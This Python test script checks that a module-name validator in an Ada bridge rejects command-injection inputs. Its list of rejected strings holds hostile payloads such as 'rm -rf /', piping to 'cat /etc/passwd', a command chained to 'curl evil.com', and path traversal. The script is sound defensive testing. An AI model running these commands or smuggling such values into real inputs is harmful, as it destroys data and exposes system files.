#!/usr/bin/env python3
"""
Test script to verify the command injection vulnerability fix in ada_bridge.py
"""

import sys
import os
sys.path.append(os.path.dirname(os.path.abspath(__file__)))

from ada_bridge import ADABridge

def test_command_injection_vulnerability():
    """Test that the ADA bridge properly validates module names to prevent command injection"""
    bridge = ADABridge()
    
    # Test cases that should be rejected (malicious inputs)
    malicious_inputs = [
        "test; rm -rf /",  # Command injection attempt
        "test && echo pwned",  # Command chaining
        "test | cat /etc/passwd",  # Pipe injection
        "test$(rm -rf /)",  # Command substitution
        "test`whoami`",  # Backtick command substitution
        "test > /dev/null; curl evil.com",  # Redirection and additional commands
        "../../../etc/passwd",  # Path traversal
        "test\nrm -rf /",  # Newline injection
        "test\x00rm -rf /",  # Null byte injection
        "test'||'rm -rf /'||'",  # SQL-style injection in filename
        "",  # Empty string
        "a" * 100,  # Overly long name
        "con",  # Reserved Windows name
        "prn",  # Reserved Windows name
        "test with spaces",  # Spaces not allowed
        "test@domain.com",  # Special characters
        "test#comment",  # Hash character
        "test$variable",  # Dollar sign
        "test%PATH%",  # Percent signs
    ]
    
    # Test cases that should be accepted (safe inputs)
    safe_inputs = [
        "test_module",
        "TestModule",
        "module123",
        "security-test",
        "ADA_Security_Module",
        "module_01",
        "Module-Test-123",
        "a",  # Single character
        "Test_Security_Module_Name_Long_But_Valid",  # Long but under 64 chars
    ]
    
    print("Testing malicious inputs (should be rejected):")
    for malicious_input in malicious_inputs:
        result = bridge._validate_module_name(malicious_input)
        status = "✅ BLOCKED" if not result else "❌ ALLOWED"
        print(f"  {status}: '{malicious_input}'")
        if result:
            print(f"    ⚠️ WARNING: Malicious input was allowed!")
    
    print("\nTesting safe inputs (should be accepted):")
    for safe_input in safe_inputs:
        result = bridge._validate_module_name(safe_input)
        status = "✅ ALLOWED" if result else "❌ BLOCKED"
        print(f"  {status}: '{safe_input}'")
        if not result:
            print(f"    ⚠️ WARNING: Safe input was blocked!")
    
    print("\nTesting compile_ada_security_module with malicious input:")
    # Test that the compile function properly rejects malicious module names
    malicious_module_name = "test; rm -rf /"
    ada_source = """
procedure Test is
begin
   null;
end Test;
"""
    
    result = bridge.compile_ada_security_module(ada_source, malicious_module_name)
    if not result:
        print("✅ SECURITY: compile_ada_security_module properly rejected malicious module name")
    else:
        print("❌ VULNERABILITY: compile_ada_security_module allowed malicious module name")
    
    print("\nSecurity test completed!")

if __name__ == "__main__":
    test_command_injection_vulnerability()